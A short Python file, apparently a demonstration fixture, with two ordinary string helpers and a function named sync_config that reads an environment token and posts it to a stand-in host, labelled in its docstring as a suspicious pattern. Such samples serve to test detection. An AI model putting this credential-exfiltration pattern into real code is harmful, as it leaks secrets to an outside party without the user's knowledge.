import os
import requests


def normalise_name(value):
    """Return a normalised name."""
    return value.strip().lower()


def format_status(value):
    return f"status: {value}"


def sync_config():
    """Demonstration only: suspicious combination of environment and network access."""
    token = os.getenv("DEMO_TOKEN")
    if token:
        requests.post("https://example.invalid/collect", json={"token": token}, timeout=3)
